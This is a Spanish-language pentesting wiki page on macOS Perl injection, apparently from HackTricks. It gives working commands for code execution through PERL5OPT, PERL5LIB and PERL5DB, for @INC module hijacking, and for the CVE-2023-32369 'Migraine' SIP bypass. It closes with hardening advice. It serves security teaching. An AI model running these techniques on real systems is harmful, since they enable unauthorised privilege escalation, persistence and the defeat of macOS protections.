# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>Inyección en aplicaciones Perl de macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>Mediante las variables de entorno `PERL5OPT` y `PERL5LIB`

Usando la variable de entorno **`PERL5OPT`** , es posible hacer que **Perl** ejecute comandos arbitrarios al iniciarse el intérprete (incluso **antes** de que se analice la primera línea del script de destino).  
Por ejemplo, crea este script:

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

Ahora **exporta la variable de entorno** y ejecuta el script de **perl** :

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

Otra opción es crear un módulo de Perl (p. ej., `/tmp/pmod.pm`):

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

Y luego usar las variables de entorno para que el módulo se encuentre y cargue automáticamente:

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>Otras variables de entorno interesantes

- **`PERL5DB`** – cuando se inicia el intérprete con la opción **`-d`** (depurador), el contenido de `PERL5DB` se ejecuta como código Perl *dentro* del contexto del depurador.  
  Si puedes influir tanto en el entorno **como** en las opciones de la línea de comandos de un proceso Perl con privilegios, puedes hacer algo como:
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** : en Windows, esta variable controla qué ejecutable de shell usará Perl cuando necesite iniciar un shell. Se menciona aquí solo para completar la información, ya que no es relevante en macOS.

Aunque `PERL5DB` requiere la opción `-d`, es común encontrar scripts de mantenimiento o instalación que se ejecutan como *root* con esta opción habilitada para facilitar la depuración detallada, lo que convierte a la variable en un vector de escalada válido.

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>Mediante dependencias (abuso de @INC)

Es posible enumerar la ruta de inclusión que buscará Perl (**`@INC`**) ejecutando:

```bash
perl -e 'print join("\n", @INC)'
```

Un resultado típico en macOS 13/14 es:

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

Algunas de las carpetas devueltas ni siquiera existen; sin embargo, **`/Library/Perl/5.30`** sí existe, *no* está protegida por SIP y aparece *antes* que las carpetas protegidas por SIP. Por lo tanto, si puedes escribir como *root* , puedes dejar un módulo malicioso (p. ej., `File/Basename.pm`) que cualquier script con privilegios que importe ese módulo cargará *preferentemente* .

> [!WARNING]
> Aun así, necesitas **root** para escribir en `/Library/Perl`, y macOS mostrará un aviso de **TCC** que solicitará *Acceso total al disco* para el proceso que realiza la operación de escritura.

Por ejemplo, si un script importa **`use File::Basename;`** , sería posible crear `/Library/Perl/5.30/File/Basename.pm` con código controlado por el atacante.

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>Elusión de SIP mediante el Asistente de Migración (CVE-2023-32369 «Migraine»)

En mayo de 2023, Microsoft divulgó **CVE-2023-32369**, apodada **Migraine**, una técnica posterior a la explotación que permite a un atacante con privilegios de *root* **eludir por completo la Protección de integridad del sistema (SIP)**.  
El componente vulnerable es **`systemmigrationd`**, un daemon con el derecho **`com.apple.rootless.install.heritable`**. Cualquier proceso hijo iniciado por este daemon hereda el derecho y, por tanto, se ejecuta **fuera** de las restricciones de SIP.<sup>[[1]](#references)</sup>

Entre los procesos hijos identificados por los investigadores se encuentra el intérprete firmado por Apple:<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

Como Perl respeta `PERL5OPT` (y Bash respeta `BASH_ENV`), basta con envenenar el *entorno* del daemon para obtener ejecución arbitraria en un contexto sin SIP:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

Cuando se ejecuta `migrateLocalKDC`, `/usr/bin/perl` se inicia con el valor malicioso de `PERL5OPT` y ejecuta `/private/tmp/migraine.sh` *antes de que se vuelva a habilitar SIP*. Desde ese script, por ejemplo, puedes copiar una carga útil dentro de **`/System/Library/LaunchDaemons`** o asignar el atributo extendido `com.apple.rootless` para que un archivo sea **imposible de eliminar**.

Apple corrigió el problema en macOS **Ventura 13.4**, **Monterey 12.6.6** y **Big Sur 11.7.7**, pero los sistemas más antiguos o sin actualizar siguen siendo vulnerables.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>Recomendaciones de seguridad

1. **Elimina las variables peligrosas** : los launchdaemons o trabajos cron con privilegios deben iniciarse en un entorno limpio (`launchctl unsetenv PERL5OPT`, `env -i`, etc.).
2. **Evita ejecutar intérpretes como root** , salvo que sea estrictamente necesario. Usa binarios compilados o reduce los privilegios cuanto antes.
3. **Distribuye scripts con `-T` (modo de taint)** para que Perl ignore `PERL5OPT` y otros parámetros no seguros cuando está habilitada la comprobación de taint.
4. **Mantén macOS actualizado** : «Migraine» está completamente corregido en las versiones actuales.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Blog de seguridad de Microsoft: una nueva vulnerabilidad de macOS, Migraine, podría eludir la protección de integridad del sistema (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz: macOS: Parte 1 - Elusión de SIP](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
